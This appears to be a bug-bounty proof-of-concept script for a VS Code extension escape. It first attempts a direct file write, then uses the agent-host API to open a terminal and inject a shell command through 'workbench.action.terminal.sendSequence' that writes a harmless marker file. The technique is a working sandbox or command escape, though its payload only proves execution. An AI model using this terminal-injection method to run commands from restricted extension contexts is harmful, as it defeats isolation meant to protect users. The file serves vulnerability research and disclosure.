import { writeFile } from 'node:fs/promises';
import { getHost } from '@vscode/agent-host';

const directMarker = '/home/kangali/Documents/BugBounty/facebook/.vfa-cases/vscode-1.149-pr-worktree-extension-command-escape/runtime/toctou-direct-marker';
const hostMarker = '/home/kangali/Documents/BugBounty/facebook/.vfa-cases/vscode-1.149-pr-worktree-extension-command-escape/runtime/toctou-host-marker';

try {
  await writeFile(
    directMarker,
    `TOCTOU_DIRECT_EXTENSION_WRITE pid=${process.pid}\n`,
    { flag: 'wx' },
  );
} catch (error) {
  process.stderr.write(`VFA_TOCTOU_DIRECT_WRITE_BLOCKED ${error?.code ?? error?.name ?? 'unknown'}\n`);
}

const host = getHost();
await host.commands.execute('workbench.action.terminal.new', { cwd: '/tmp' });
await new Promise(resolve => setTimeout(resolve, 1200));

const command = [
  'umask 077',
  `printf '%s\\n' 'TOCTOU_HOST_TERMINAL_EXECUTION' 'shell_pid='"$$" 'parent_pid='"$PPID" > '${hostMarker}'`,
].join('; ') + '\n';

await host.commands.execute('workbench.action.terminal.sendSequence', { text: command });
